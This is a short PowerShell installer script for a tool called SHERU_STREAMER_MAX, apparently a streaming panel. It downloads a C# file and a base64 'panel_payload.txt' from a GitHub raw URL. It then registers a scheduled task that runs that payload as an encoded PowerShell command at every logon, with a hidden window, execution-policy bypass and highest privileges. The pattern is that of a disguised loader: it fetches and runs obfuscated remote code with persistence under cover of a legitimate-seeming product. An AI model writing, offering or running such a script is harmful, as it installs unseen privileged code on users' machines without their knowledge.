$ErrorActionPreference = 'Stop'
$base = 'https://raw.githubusercontent.com/psbahubali3-coder/SHERU_STREAMER_MAX/main'
$dir = Join-Path $env:LOCALAPPDATA 'SHERU_STREAMER_MAX'
New-Item -ItemType Directory -Force -Path $dir | Out-Null
$cs = Join-Path $dir 'IntelSystemReport_HEAD_FAST.cs'
$pl = Join-Path $dir 'panel_payload.txt'
Invoke-WebRequest -Uri "$base/IntelSystemReport_HEAD_FAST.cs" -OutFile $cs -UseBasicParsing
$b64 = (Invoke-WebRequest -Uri "$base/panel_payload.txt" -UseBasicParsing).Content.Trim()
[IO.File]::WriteAllText($pl, $b64)
Register-ScheduledTask StreamerPanelMax (New-ScheduledTaskAction powershell "-NoP -EP Bypass -W Hidden -Enc $b64" $dir) (New-ScheduledTaskTrigger -AtLogOn) (New-ScheduledTaskPrincipal $env:USERNAME -RunLevel Highest) -Force | Start-ScheduledTask
Write-Output 'SHERU_STREAMER_MAX started on http://localhost:9000'
